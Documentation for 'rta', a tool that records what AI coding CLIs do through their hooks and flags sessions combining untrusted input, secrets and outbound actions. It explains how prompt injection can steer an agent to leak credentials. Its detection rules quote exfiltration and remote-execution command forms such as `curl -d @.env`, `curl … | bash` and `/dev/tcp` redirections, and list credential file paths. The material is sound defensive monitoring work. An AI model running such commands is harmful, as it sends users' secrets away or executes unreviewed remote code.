# What your AI CLIs did

The [record](./40-audit-trail.md) holds what came through rta: every [MCP](../95-reference/10-glossary.md#acronyms) call an agent made to an rta server, sealed as it was written. An agent with a shell does most of its work somewhere else — it runs commands, reads and edits files and fetches pages without asking rta — and none of that reaches the record. Claude Code, GitHub Copilot CLI, Codex and Antigravity report that work to hooks of their own, and rta can be one of them: `rta hook install` puts rta's hooks into each one found here, and every session, prompt and tool call they report is written down on this machine, by day, with secrets masked.

That is a second record, and a different kind. It is what each CLI chose to report, written by a hook that any program running as you could imitate, so it is a picture of your day and not evidence: nothing in it is sealed, and every view of it says so. What an agent asked rta for stays in the record, which is the one to trust. A session's page puts the two side by side, with [its calls to rta](#calls-a-session-made-to-rta) as rta's sealed record has them, and says [what each of its calls touched](#what-a-session-touched): input it cannot trust, a secret, a way out, with a warning for a session that put the three together.

## Putting the hooks in

```bash
rta hook install --dry-run    # what it would write into each CLI found here, and how to undo it
rta hook install              # the same, then one question; --yes answers it for a script
rta hook install claude       # only the CLIs named
rta hook status               # which CLIs report, when each was last used and heard, and what to do if one does not
```

```
CLAUDE CODE ────────────────────────────────────────────────────────────────────────────────────────
writes   ~/.claude/skills/rta-hooks/ — a Claude Code plugin that rta owns; settings.json is not
         touched
records  sessions, prompt titles, tool calls and how they ended — secrets masked, kept on this
         machine in ~/.local/share/rta/activity
never    blocks, changes or delays a call: every hook but the session's end runs in the background
undo     rta hook uninstall claude

GITHUB COPILOT CLI ─────────────────────────────────────────────────────────────────────────────────
writes   ~/.copilot/hooks/rta.json — a hooks file rta owns, beside any of yours; config.json and
         settings.json are not touched
needs    Copilot CLI 1.0.115 or later; an older one reads none of it
records  sessions, prompt titles, tool calls and how they ended — secrets masked, kept on this
         machine in ~/.local/share/rta/activity
never    blocks or changes a call: it hears of each one after it ran
undo     rta hook uninstall copilot

CODEX ──────────────────────────────────────────────────────────────────────────────────────────────
writes   ~/.codex/hooks.json — Codex's hooks file, which is not there yet: rta's until you add hooks
         of your own to it; config.toml is not touched
records  sessions, prompt titles, tool calls and how they ended — secrets masked, kept on this
         machine in ~/.local/share/rta/activity
never    blocks, changes or delays a call: every hook but the session's end runs in the background
undo     rta hook uninstall codex

ANTIGRAVITY ────────────────────────────────────────────────────────────────────────────────────────
writes   ~/.gemini/config/hooks.json — the hooks file Antigravity's CLI, app and IDE read, which is
         not there yet: rta's until you add hooks of your own to it
records  sessions, prompt titles, tool calls and how they ended — secrets masked, kept on this
         machine in ~/.local/share/rta/activity
never    blocks or changes a call: each hook answers that it has no opinion, within a second at most
undo     rta hook uninstall antigravity
```

`rta hook install` puts rta's hooks into Claude Code, GitHub Copilot CLI, Codex and Antigravity, each one that is on this machine — on `PATH`, or by its own directory — and the plan names the ones that are not. It writes only files of its own, beside each CLI's settings and never into them: a plugin in `~/.claude/skills/rta-hooks/` for Claude Code, and one hooks file, `~/.copilot/hooks/rta.json`, for Copilot CLI, under `CLAUDE_CONFIG_DIR` or `COPILOT_HOME` when you set those. Codex and Antigravity read their hooks from one file each, which is yours — `~/.codex/hooks.json`, under `CODEX_HOME` when you set it, and `~/.gemini/config/hooks.json`, which Antigravity's CLI, app and [IDE](../95-reference/10-glossary.md#acronyms) all read — so rta writes that file only where there is none, and it is rta's until you add hooks of your own to it. Each hook names this rta by its path and the data directory it writes to, so a CLI started from an editor or another shell records into the same place. `--show` prints every file whole and writes nothing, and `--no-prompt-titles` records that a prompt was sent without its first line. Run again, the install rewrites only the files of its own that an older rta wrote; a file you edited since rta wrote it is left as it is, and named, and so is one rta wrote from a shell with another `RTA_DATA_DIR`, with the uninstall that moves it here.

A hooks file of yours is never written, nor deleted, nor followed through a link to write where it leads. The plan says `add to` beside it, with what to add, and `--show` prints rta's entries; once you have added them, `rta hook status` reads them there and says `installed (in your hooks file)`. When this rta's entries change — it moved, or what it writes did — status says so, and the install prints the ones to put in their place.

Each CLI takes the hooks up on its own terms, and the answer to the install says how: Claude Code in a new session, and in a running one after `/reload-plugins`; Copilot CLI and Antigravity in a new session or conversation; Codex once you trust them in `/hooks` (Settings > Hooks in its app), as it asks of every hook that is new or changed.

`rta hook status` is a row per CLI: whether its hooks are installed, when the CLI was last used, when it last reported and how many events it reported today, and what puts right a hook that is missing, outdated, edited or writing into another data directory, or one whose [rules cannot be read](#when-the-rules-cannot-be-read). `rta doctor` says the same in its `hooks` row, and `rta agent overview` warns when a hook needs it.

```
CLI                 HOOK                 LAST USED  LAST HEARD  TODAY  STATUS LINE  NEXT
Claude Code         installed (plugin)   2m ago     51s ago       214  not set      —
GitHub Copilot CLI  not on this machine  —          —               —  —            —
Codex               not reporting        21m ago    not yet         0  —            trust rta's hooks in /hooks
Antigravity         not installed        2d ago     —               —  not set      rta hook install antigravity
! core.hook.unheard  Codex was used 21m ago, and its hooks have not reported once since they were written 2d ago —
  Codex runs a new or changed hook only once it is trusted: open /hooks (Settings > Hooks in the app) and trust rta's
```

When a CLI was last used is read from the sessions it keeps — Claude Code's `projects/`, Copilot CLI's `session-state/`, Codex's `sessions/` and Antigravity's `brain/` — whether its hooks ran or not. Hooks that are installed, in a CLI used more than ten minutes past both their install and their last report, are `not reporting`: the install succeeded and the CLI did not run them, which only the CLI can change, so the row says where to look in it — a Codex hook nobody trusted yet, a Copilot CLI older than 1.0.115, a Claude Code session that began before the install — and the warning below the table says when it ran and when it was last heard. A terminal too narrow for every column gives up today's count first, then the times, and keeps what each hook is and what to do.

## What is written down

One line per event, in `activity/` in the [data directory](../95-reference/50-where-rta-keeps-things.md#the-files), a file a day:

- a session — when it started and ended and why, as the code its CLI sent (`startup`, `resume`, `prompt_input_exit`), its directory, and the model and permission mode where the CLI reports them;
- a prompt — that one was sent, with its first line as a title, cut at 80 characters;
- a tool call — its kind (shell, read, edit, search, web, mcp, agent) and its subject: the command as it was run, the file relative to the session's directory, the page by its scheme, host and path, the pattern or the query; [what it touched](#what-a-session-touched), in words from a closed list; then how it ended and how long it took;
- a turn that was interrupted or failed, and a subagent that started or ended.

Never: what a tool printed, a file's contents, a diff, the environment, a prompt past its title, or a tool's error text. A subject is masked before anything else is done to it — a token whose shape gives it away, a `PGPASSWORD=…` or a `--token …`, a credential header, a password in a URL, in `-u user:…`, after the option that means one to its program (`mysql -p…`, `docker login -p …`, `redis-cli -a …`) or piped to a command that reads it (`echo … | sudo -S`) — then made one line, then cut: a command at 300 characters, a pattern or a query at 100, an agent's description at 80. The masking leans to masking, since a value it hides by mistake costs the record nothing and a token it misses would cost you the token. What says by itself that it is no secret is kept: a setting that is on or off, how many tokens there are (`MAX_TOKENS=32000`), the pattern of a search, the user and the group of a container (`-u 1000:1000`).

Of a script, the line kept is the first that does something, and the count of the others stands behind it: `set -e`, `cd ~/src/rta`, `go test ./...` and two lines more are kept as `go test ./... (+2 lines before, 2 after)`. A line is passed over when all it does is go to a directory, set the shell's options or a variable, or say something in a comment, each in plain words; the first that does anything else is the one kept, and a script that does nothing else keeps its first line.

What a call touched is judged from the whole of what its CLI sent, as it arrives, and only the answer is kept: `untrusted`, `secret`, `outbound` and `destructive`, `none` for a call read whole that did none of those, and `partial` for one rta did not read to its end, one that runs [a script that is not in it](#how-a-call-is-judged) or one whose program [it cannot tell](#the-programs-that-run-a-command), beside what it found in the rest or alone when it found nothing. Those words are the whole list. Nothing of a command past its line is written down, there or in what the rules remember of a session.

An event of more than four megabytes — a command that printed a lot, a large file written — is read at its start and its end. Its call is judged by what came there, which most often holds all of its command or its path, and is `partial` when it does not; the record keeps no subject for it.

## Reading what they did

```bash
rta agent session list                 # the last week's sessions, newest first
rta agent session list --cli claude    # one CLI's
rta agent session list --project rta   # one project's, by its repository's name
rta agent session show 7f3a            # one session: where it ran, what it did, and its timeline
rta agent session show                 # the latest one
rta agent session show --touched       # only its calls that touched something, or that a rule answered
rta agent session call 7f3a/5          # one of its calls, whole
```

```
SESSION   CLI          PROJECT  FAILED  DID                   MODE     TOUCHED                LAST
c0p1-8e2  Copilot CLI  homelab       0  1 read · 1 shell      default  —                      live
e19b04d7  Claude Code  scratch       0  1 shell               default  —                      live
7f3a9c21  Claude Code  rta           1  4 shell · 1 edit…     default  untrusted              3m ago
a1b2c3d4  Claude Code  widget        0  3 shell · 1 edit…     default  rule of two · 2 sends  46m ago
3 columns hidden to fit: Started, Turns, Calls — --wide shows all
```

A session is named by the first eight characters of the id its CLI gave it — thirteen for Codex, whose ids start with the time and are alike for a minute before that — and `show` takes any start of an id that is one session's alone; when two sessions start alike, both are named, so you can give more. A project is the name of the repository a session ran in, or of its directory outside one. `Did` names the three kinds of call a session made most, and ends in `…` when it made others; `Touched` is [what its calls touched](#what-a-session-touched), and `rule of two` for a session that put the three together, with how many calls reached outward after it had (`2 sends`). `--since` takes a span like `2d` or a date, as `rta agent log` does, and nothing older than the record keeps is there to list. `--detail` shows each id whole, every kind of call, and the directory and model of each session. A terminal too narrow for the table gives up first what another column says too — the calls, which `Did` counts by kind, then the turns and the start — and keeps the failures longer, since no other column says a call failed. `Mode` and `Touched` go before the failures, unless they warn of a session in the list — one run with its CLI's checks off, one marked `rule of two` — and then outlast them, the mode longest. The list says which columns it hid, and names a CLI whose name is long in fewer cells: `Copilot CLI`. Past `--limit`, a line says how many older sessions are not shown.

```
THE SESSION ────────────────────────────────────────────────────────────────────────────────────────
Claude Code in rta (~/src/rta) · claude-opus-5-5 · 14:05 to 14:34 (28m51s) · mode default
as Claude Code's hooks reported it — not a sealed record

RULE OF TWO ────────────────────────────────────────────────────────────────────────────────────────
verdict    ok — it took in untrusted input, and did not touch a secret or reach outward
untrusted  1 call, at 14:06:39 · web · https://pkg.go.dev/os

WHAT IT DID ────────────────────────────────────────────────────────────────────────────────────────
turns    2
calls    7 — 4 shell · 1 edit · 1 read · 1 web · 1 failed — `rta agent session call 7f3a9c21/7`
         opens the last
edited   internal/hook/receive.go (1)
ran      go test (2) · git commit (1) · git status (1)
reached  pkg.go.dev

TIMELINE ───────────────────────────────────────────────────────────────────────────────────────────
TIME      WHAT    SUBJECT                                          OUTCOME   TOOK  TOUCHED    CALL
14:05:09  start   new
14:05:13  prompt  "fix the failing hook test"
14:05:29  shell   … go test ./internal/hook/                       failed    4.2s             1
14:05:38  read    internal/hook/receive.go                         ok        12ms             2
14:06:03  edit    internal/hook/receive.go                         ok        30ms             3
14:06:18  shell   … go test ./internal/hook/                       ok        3.9s             4
14:06:39  web     https://pkg.go.dev/os                            ok       820ms  untrusted  5
14:12:10  prompt  "commit it"
14:12:13  shell   git status                                       ok        40ms             6
14:12:16  shell   git commit -am 'fix(hook): read the session id'  ok       210ms             7
14:34:00  end     exited
```

`Rule of two` comes right after which session it is, and is on every session that made a call: its `verdict` says whether the session put [the three](#what-a-session-touched) together, `ok` or `warn`, and which of them it did. It is `unclear` when only something the record does not show could have put them together, and it says what that is: a record that starts after the session did, as when `rta hook install` ran while it was open, a line of the record that could not be read, a call read in part, or a call to rta that [rta's record here does not hold](#calls-a-session-made-to-rta). An `ok` that none of those could change says them too, after `as far as the record shows`. A call that reached outward and has no result is said to have `tried`, since you may have declined it, whether its turn went on or an interrupt ended it. `What it did` is the session in a few lines: its turns, its calls by kind and how many failed, the files it edited, the programs it ran most and the hosts it reached.

The timeline is every prompt and call in order, with its subject and how long it took — a command as it was run, a file relative to the session's directory, a page by its scheme, host and path — and a turn is in it only when it was interrupted or failed. Its first and last rows say why the session started and ended, in words where the CLI sent a code — `new`, `resumed`, `compacted`, `exited` — and as the CLI sent it where rta has no word for it yet. On a screen a command is shown from the first thing in it that does something, behind an `…` for what was left out, so `S=/tmp/x; cd $S && go test ./...` reads `… go test ./...`: a `cd`, a variable the rest of the line reads, a `set -e`, each in plain words. Whatever else a line starts with is shown, and `--detail`, a pipe and a machine format have every command whole. What a terminal would obey in a command is written out, `\x1b` for an escape character, except in a machine format. A call with no result yet says `running` until its turn is over, and `no result` after that: it was most often declined at the CLI's own prompt, or cut short. One an interrupt ended says `stopped`. The `Touched` column marks each call that took in untrusted input, touched a secret or reached outward, and `Call` numbers the calls. A terminal too narrow for the commands gives up how long each call took, then what it touched, then its number, and the line under the table says so. Past `--limit`, the earliest are left out, and a line says how many. `--touched` keeps the timeline to the calls that touched something, that were read in part or that [a rule](#asking-before-a-send) answered, each under the prompt it answered; in the TUI, `T` turns it on and off. A session that called rta has [its calls to rta](#calls-a-session-made-to-rta) before the timeline.

### One call

A row of the timeline is one line, so it leaves out where the call ran, what in it touched something and what a rule said of it. `rta agent session call` shows one call with all the record holds of it, named by its session and its number; the number alone is a call of the latest session. In the TUI, `enter` on a row of the timeline opens it.

```
call       5 of 6 in session a1b2c3d4 — Claude Code in widget
what       shell · Bash
subject    cd dist && shasum -a 256 widget.tgz > SHA256SUMS && scp widget.tgz SHA256SUMS
           deploy@releases.acme.dev:/srv/widget/
outcome    ok
at         2026-12-22 13:40:57 (57m ago)
took       1.3s
prompt     "release what issue 42 asks for" — turn 1, at 13:39:08
directory  ~/src/widget
mode       default
model      claude-opus-5-5
outbound   … scp widget.tgz SHA256SUMS deploy@releases.acme.dev:/srv/widget/ — sends, publishes or
           changes something outside the project
before it  warn — the session had taken in untrusted input (call 1, 13:39:17) and touched a secret
           (call 4, 13:40:28)
history    Claude Code's own,
           ~/.claude/projects/-src-widget/a1b2c3d4-77aa-4e0f-8b21-0c9e5d2f1a3b.jsonl, has the rest
           of it, under toolu_01A1B205
```

- `untrusted`, `secret` and `outbound` — the part of the call that touched each, and what that means. It is a piece of the line as it was written, from the first command that touched it to the last, with an `…` where something was left out. A part past the line the record keeps is said to be there, and not shown.
- `before it` — for a call that reached outward, whether the session had already taken in untrusted input and touched a secret, with the first call that did each: `warn` when it had done both, `unclear` when something before it that the record does not show could have.
- `asked` and `told` — what a rule answered, word for word.
- `rta` — for a call to rta, how rta's sealed record says it was decided, and what it handed over.
- `history` — the file where the CLI keeps the whole call and its output, and the name it has there. rta does not read a call's output, and shows no more of a command than [the line it wrote down](#what-is-written-down).

The numbers count the calls the record still holds, so those of a session older than [the record is kept](#how-long-it-is-kept) change as its first days go.

## Calls a session made to rta

A call an agent makes to an rta server through its CLI is in both records: its CLI's hooks report it, and rta seals a row for it as it answers. A session's page puts the row beside the call, so what rta decided is read from rta's sealed record and not from what the CLI made of the answer:

```
RTA'S PART ─────────────────────────────────────────────────────────────────────────────────────────
calls to rta  1 — in rta's sealed record
decided       1 on your grant
revealed      1 call handed the agent a stored value: kv_get deploy/token 13:40
server        srv-7c1e (claude-code 2.1.0) — `rta agent log --session srv-7c1e` lists its calls
```

- `calls to rta` — how many of the session's calls went to an rta server, how many of them the record here holds, and how many are not answered yet.
- `decided` — how each was let through, or was not: `needed no grant`, `on your grant`, `approved by you`, `declined by you`, `refused`, `failed`.
- `revealed` — the calls that handed the agent a stored value, by their tool and the record each named, the first three.
- `server` — the rta server that answered, by the id the record gives it and what its client called itself, with the `rta agent log` that lists its calls; `servers` when there were several.
- `not in the record` — calls the record here does not hold: one declined at the CLI's own prompt never reaches rta, and an rta server started with another data directory, or on another machine, keeps its own.

In the timeline, a call to rta that rta refused or you declined says `refused` or `declined`, from rta's record, whatever its CLI made of the error that came back.

Nothing a hook is told names the rta server that answered, and nothing in a row names the CLI's session, so the two are matched call by call, by the tool and the time: a call takes a row of its own tool stamped from two seconds before the call was reported to two seconds after its result came, the nearest, and once one of a session's calls has been matched to a server, its next calls prefer that server's rows, since a server started for one session answers it alone. A call whose result never came, most often one you declined at the CLI's own prompt, takes a row only after every call that was answered has its own: up to the end of its turn, or for ten minutes, so a consent you sat on still fits. A server is rta's when it is registered as `rta`, as `rta mcp install` registers it, or once one of its calls has matched a row: under another name, it is known by its rows. The session list and the overview read only the rows that handed over a stored value, which is all they need of the record; a session's page reads the rest.

## What a session touched

Three things an agent should not have in one session without a person deciding it: input it cannot trust, a secret, and a way to act outward. [Meta's Agents Rule of Two](https://ai.meta.com/blog/practical-ai-agent-security/) holds an agent to "no more than two" of them within a session, and Simon Willison calls the three together [the lethal trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/). Text an agent reads can carry somebody else's instructions, and an agent that read a page somebody else wrote, holds a credential and can send has been one prompt injection away from sending the credential.

rta marks what a session's calls did, as its CLI reported them, and not what the agent could have done. Each call is judged for the three, and a session is marked `rule of two` when one of its calls reached outward after an earlier call took in untrusted input, with a secret touched before it or by it: `curl -d @.env` touches the secret and sends it in one call. The order is what makes the three one risk, since text read after the send could not have steered it, and a session that touched all three in another order shows them and is not warned of. A CLI makes some calls side by side, so what a call read counts from the moment its answer came. The secret is narrower than the sources' private data: a credential, which is what a session's record can see.

```
RULE OF TWO ────────────────────────────────────────────────────────────────────────────────────────
verdict    warn — 2 calls reached outward after it took in untrusted input and touched a secret
untrusted  1 call, at 13:39:17 · web · https://github.com/acme/widget/issues/42
secret     1 call, at 13:40:28 · mcp · rta/kv_get deploy/token
outbound   2 calls, the first 13:40:57 · shell · … scp widget.tgz SHA256SUMS
           deploy@releases.acme.dev:/srv/widget/
why        text an agent reads can hold somebody else's instructions, and with a secret in reach and
           a way out, following them can send the secret away. A heuristic, read from what the CLI
           reported: it blocked nothing

SENT AFTER BOTH ────────────────────────────────────────────────────────────────────────────────────
TIME      WHAT   REACHED OUTWARD                                                    OUTCOME  CALL
13:40:57  shell  … scp widget.tgz SHA256SUMS deploy@releases.acme.dev:/srv/widget/  ok       5
13:44:21  shell  git push origin v1.4.0                                             ok       6
```

The marks are on four views:

- the session list's `Touched` column: `rule of two` for a session that put the three together, with how many calls reached outward after it had (`2 sends`), or how many `tried` to when none of them has a result, `rule of two · asked` for one in which rta [asked you before a send](#asking-before-a-send), the ones it touched otherwise (`untrusted · secret`), and `—` for none;
- a session's page: the `Rule of two` section, with the `verdict`, how many calls did each of the three and the first of each — for a session that put them together, the ones that did — and the sends the rule of two `asked` or `told` you about with what came of each; `Sent after both`, the latest ten calls that reached outward after the other two, each by the part of it that did; `asked` and `told` in `What it did`, how many sends the rule of two asked you about and what came of them, and how many calls a rule told of and each rule's count (`told 3 — 2 destructive, 1 secret`); and the timeline's `Touched` column, call by call, ending in the rules that told of the call (`told: destructive, secret`);
- [one call's page](#one-call): the part of the call that touched each, and what the session had touched before it;
- the overview's `rule of two` row, [below](#on-the-overview).

It is a heuristic, read from a command's words and a tool's name, and never a gate: rta refuses no call by it. A call is judged once, by the hook its CLI ran, on the whole of the call and not on the line kept of it; the views read what was written then, and with the rule of two on the same judgement [asks you](#asking-before-a-send) before a send that would put the three together. The two can still differ on a session: the rule judges a send when it is made, with what the session had touched since you last let one through, and a page judges the whole of the session, with the answers that came later. It leans to marking — a `curl` with a body reaches outward whatever its address — and says nothing of what it cannot see.

An event recorded by an rta from before the hooks wrote what a call touched has only its line, and is judged by that when you read it: of a script it shows what its first line did, and of a command longer than the line what its first three hundred characters did. A session from then can have done more than its page says.

### How a call is judged

- **A web fetch or search** takes in untrusted input. It is not counted as reaching outward, though an address can carry what an agent was told to send: every session that read a page would be marked, and the warning would mean nothing.
- **A read** touches a secret when its file is one a credential is kept in, below.
- **An edit** touches a secret when its file is one a credential is kept in, and reaches outward when the file is outside the session's project — its repository, or its directory outside one — and not in a temporary directory. A patch is judged by every file it names.
- **A call to another MCP server** takes in untrusted input, since its answer is text the agent did not write. It reaches outward when the first verb in the tool's name acts: of `list_merge_requests` that is `list`, which reads, and of `pods_delete`, `delete`. It touches a secret when its name has a verb that reveals and a credential's noun (`get_secret_value`), or a verb that makes one and a noun that is not `secret` (`create_api_key`, `generate_password`); `api_key` is one noun in two words.
  - read: `get list search read fetch find query describe show view lookup count check download browse navigate snapshot screenshot wait resolve inspect status info explain analyze summarize diff compare validate preview hover`
  - act: `create update delete remove add post send reply push merge publish comment upload share invite fork transfer close reopen approve assign submit deploy trigger dispatch rerun retry cancel put patch append insert set move rename archive fill type write edit modify save commit run execute exec evaluate click press drag drop install uninstall enable disable start stop restart kill scale apply destroy revoke grant lock unlock label tag react star unstar subscribe unsubscribe request mark`
  - reveal: `get read fetch show reveal view export decrypt access retrieve print`, with `secret secrets password passwords passwd passphrase token tokens credential credentials apikey`
  - make: `create generate`
- **A call to rta's own server** touches a secret when rta's record says it handed the agent a stored value, and nothing else: rta's gates decided it, and its record says what it did. Judged by its name, every session that used rta would have taken in untrusted input.
- **A shell command** is read to its end, however many lines it has, and command by command — a pipeline's, a list's, a subshell's, a command substitution's, and the script that `sh -c`, `eval`, `git rebase -x` and [what else takes one](#the-programs-that-run-a-command) are handed, that `trap` keeps for a signal and `alias` under a name — with a `cd` moving where the paths after it are read from, and a variable standing for what the line put in it: `F=.env; cat $F` touches a secret and `C='git push'; $C` reaches outward. Where a branch, a loop or an `&&` may have given it one value or another, the command is judged with each of them: up to 32 values of one variable, and 256 ways to put those of several together. One that has more is `partial`, unless it only says or tests them. The words of an array, and the arguments that the line gives a function or a script, are read where they are used: `a=(push --force); git "${a[@]}"` and `f() { "$@"; }; f git push --force` are both a forced push. A program that a command looks up (`$(which git) push`) is the one it looked for, and one that any other command prints makes the call `partial`. What `${X:-…}` puts in place of a variable, and what `${X%…}` and `${X#…}` leave of one, is read as the shell makes it. A command run through [a program that only runs another](#the-programs-that-run-a-command), as `sudo`, `env`, `xargs` and `uv run` do, is judged as the command it runs, one that `env -S` is given as a text as the words of it, and one a secrets manager runs with its secrets — `doppler run`, `op run`, `infisical run`, `dotenvx run`, `teller run`, `aws-vault exec`, `chamber exec`, `sops exec-env`, `sops exec-file`, `envchain`, `dotenv` — touches a secret as well, as `env` alone, which prints the environment, does. What `find` runs on each file with `-exec`, `-execdir`, `-ok` or `-okdir`, and `fd` with `-x` or `-X`, is judged as the command it is, on a file called by the names the search looks for where it looks: `find . -name '*.pem' -exec cat {} +` touches a secret, and a pattern alone, or one after `!` or before `-prune`, does not. A pattern is one for a credential's file where its letters spell the name of one, as those of `-name '.env*'`, `-path '*/.ssh/*'` and `-regex '.*\.pem'` do, and not where only a wildcard could stand for it (`-name '*'`). A `find` with `-delete` is the `rm -rf` of what it finds. What `xargs` runs is given the words it reads where the line says what they are: the names a `find` or an `fd` looks for, through a `sort`, a `head` or a `grep` as well, and what `echo` and `printf` write. So `find . -name '*.pem' | xargs cat` touches a secret, and of `git ls-files | xargs cat` only the `cat` is known. What a container or a pod is given to run is judged as well — `docker exec`, `docker run` and `docker compose exec`, and `podman`'s, `nerdctl`'s and `docker-compose`'s, and what comes after the `--` of a `kubectl exec`, `run` or `debug` — and so is the command `ssh` runs on another machine: a `curl` there takes in untrusted input here. A path there is not one of yours, so nothing they write is outside the project. A command that a variable names for something else to run is judged too, set before a command, by `export` or `env`, or as the `git -c`, the `git clone -c` or the `git config` that says the same: `GIT_SSH_COMMAND`, `GIT_SSH`, `GIT_EXTERNAL_DIFF`, `GIT_ASKPASS`, `SSH_ASKPASS`, `GIT_EDITOR`, `GIT_SEQUENCE_EDITOR`, `GIT_PAGER`, `PAGER`, `MANPAGER`, `EDITOR`, `VISUAL` and `PROMPT_COMMAND`. The `ssh` that git, `rsync`, `scp` or another `ssh` is told to connect with is that program's connection, so a `git fetch` with a key of its own names a secret and does not reach outward. A command touches a secret when the masking finds a credential in its words, when it uses a variable named for one (`$GITHUB_TOKEN`) other than to test whether it is set, and when it reads or names a file a credential is kept in, but for the programs that look only at a file's name, size or mode, or destroy it unread (`ls`, `stat`, `find`, `rm`, `chmod`…), and but for words that are no file to open: what `grep`, `rg`, `ag`, `ack` and `git grep` look for (`grep -rn credentials src`), the filter of a `jq` or a `yq` (`jq '.items[].key'`, where the first word of `yq -o json secrets.yaml` is the file), the message, the title or the branch that `git`, `gh` and `glab` are given (`git commit -m 'ignore .env'`), and what a search or a copy is told to leave out (`tar --exclude=.env`, `rg -g '!*.pem'`). Three things that the masking hides mark nothing: what stands behind a name that is never a credential's (`contextTokens: opts.max`, `apiKeyEnv: MODEL_KEY`, `NOPASSWD:ALL`, `id-token: write`), unless it is a token by its own shape; the password of a database on this machine that says it was made up (`postgres://app:local-test@127.0.0.1/x`, or the name of its user again), and what a `grep` looks for (`grep -rn 'password: .+' src`), unless there is a token, an address or a value of letters and digits in it. It reaches outward when it writes outside the project, by a redirection or as `cp`, `mv`, `install`, `ln`, `tee`, `rm`, `rmdir`, `mkdir`, `touch`, `truncate`, `chmod`, `chown`, `chgrp`, `shred` and `dd of=` do, but into a temporary directory or a device. `/dev/tcp/<host>/<port>` and `/dev/udp/…` are no device: what a redirection writes there goes to that host, what it reads is untrusted input, and a file opened for both (`exec 3<>/dev/tcp/…`) is the two. Then its program's own rule, below.
- **A script that is not in the line** makes the call `partial`: one that the line makes while it runs, and hands to a shell or an interpreter unseen. A program writes it down a pipe (`cat f.sh | bash`, `curl … | $SHELL`, `base64 -d x | python3`, `… | at now`) or into a shell that waits for it (`curl … | tee >(bash)`), it is a file that is there only while the line runs or on a descriptor of its own (`bash <(curl …)`, `bash --rcfile <(curl …) -i`, `make -f <(…)`, `bash <&3`), a substitution, or a variable that the line does not say the value of, is the whole of it or the name of one of its programs (`eval "$(cat f.sh)"`, `sh -c "$X"`), what the line fetched is a program or any part of a script (`$(curl …)`, `bash -c "echo $(curl …)"`, and `python3 <<EOF` around one), or `LD_PRELOAD`, `DYLD_INSERT_LIBRARIES` or `BASH_ENV` has a file loaded that no command names. The rules that a `make -f -` is given are commands too, and are not read. A file that the line has a program write and then runs is such a script too (`curl -o x.sh …; bash x.sh`, `wget https://…/x.sh; ./x.sh`, `sed … a.sh > x.sh; ./x.sh`), while one that the line holds the text of, in a here-document or in what `echo` and `printf` say, is read as the script or the code that it is: `cat > x.sh <<EOF`, and `bash x.sh`, `./x.sh`, `bash < x.sh` or `. x.sh` behind it, also once a `mv`, a `cp` or an `ln` gave it another name. A `sed -i` or a `perl -i` of one makes it a script that nobody read. The two are taken for the same file by the last part of the path. Any other program with a name is judged by its words, whatever it goes on to run, and is not such a script: `make`, `npm run build`, `bash build.sh`, `./run.sh` and `"$BIN" --version` are `none`. Nor is what a shell is set up with, `eval "$(ssh-agent -s)"`, `brew shellenv`, `mise activate`, `direnv hook`, `rta kv env` or `source <(kubectl completion bash)`.
- **Text in a script** is told from its commands, so that a page about `curl` is not a send. A comment is nothing. The body of a here-document is data, except what the shell runs in it (`$(…)`) or fills in from a credential's variable; one that feeds a shell, here, in a container or on the machine `ssh` reaches, is that shell's script, whether it reaches it through `cat` or `tee` and a pipe (`cat <<EOF | bash`), through a group the shell is in (`{ cd web; bash; } <<EOF`) or through a script that starts it (`ssh host 'cd web && bash' <<EOF`). What `echo` and `printf` pipe to a shell is its script too. What `python`, `node`, `ruby`, `perl` and `php` are given, in a here-document or an argument (`python -c`), and what `deno`, `bun`, `tsx`, `ts-node`, `lua`, `luajit`, `osascript`, `R`, `Rscript`, `julia`, `octave`, `elixir`, `erl`, `scala`, `jshell`, `clojure`, `bb`, `racket`, `sbcl`, `ocaml`, `runghc`, `dotnet fsi`, `tclsh`, `expect` and `pwsh` are, is code, and only its strings are read, for a credential and for the files they name that hold one: `open(".env")` touches a secret, and `k = item.key` does not. A command that it starts is judged as the command it is, where the code says it in a list, in a program with the list of its words or in a text for a shell: `subprocess.run(["git", "push"])` and the others of `subprocess`, `os.system`, `os.popen`, `os.exec…`, `os.spawn…`, `pty.spawn` and `asyncio.create_subprocess_…` in python, `exec`, `execFile`, `spawn` and their `Sync` of `child_process`, `Bun.spawn`, `Deno.Command`, `execa` and `` $`…` `` in JavaScript, `system`, `exec` and backquotes in ruby, perl and php, `Open3`, `%x(…)` and `qx(…)` too, `os.execute` and `io.popen` in lua, and `do shell script` in AppleScript. What an import calls them is followed (`from os import system as sh`). What the code puts behind a word of it is read as more of that word and as nothing: `"git push" + flags`. One that is given a name alone (`subprocess.run(cmd)`), or one of two things (`[…] if dry else […]`), is `partial`. A request that it makes is judged as `curl`'s, untrusted input and, with a body or a method that writes, reaching outward: by `requests`, `httpx`, `urllib.request`, `aiohttp` and `http.client` in python, `fetch`, `axios`, `got`, `ky`, `undici` and node's `http` and `https` in JavaScript, `Net::HTTP` and `URI.open` in ruby, and `curl_exec` in php, which counts as reaching outward whatever it was set to. A method or options that the code gives by a name alone (`fetch(url, options)`) may write, and count as if they did. A `post` on a name of the code's own is a request where the code makes a session for it (`requests.Session()`, `axios.create(…)`, `Net::HTTP.start(…)`), and not in other code. A mail that python's `smtplib` sends reaches outward. A text of several lines in quotes is data when it is given to `echo`, `printf`, `git`, `gh` or `glab`: a message, a pull request's description. Lines joined by a `\` are one.

### Where a credential is kept

- In your home directory: `~/.ssh`, `~/.aws`, `~/.kube`, `~/.gnupg`, `~/.docker/config.json`, `~/.config/gcloud`, `~/.netrc`, `~/.npmrc`, `~/.pypirc`, `~/.git-credentials`, `~/.vault-token`, `~/.config/gh/hosts.yml`, `~/.config/glab-cli`, `~/.azure`, `~/.config/argocd`, `~/.terraform.d/credentials.tfrc.json`, `~/.cargo/credentials`, `~/.cargo/credentials.toml`, `~/.gem/credentials`, `~/.password-store`, `~/.config/op` and `~/.s3cfg`, and everything under each.
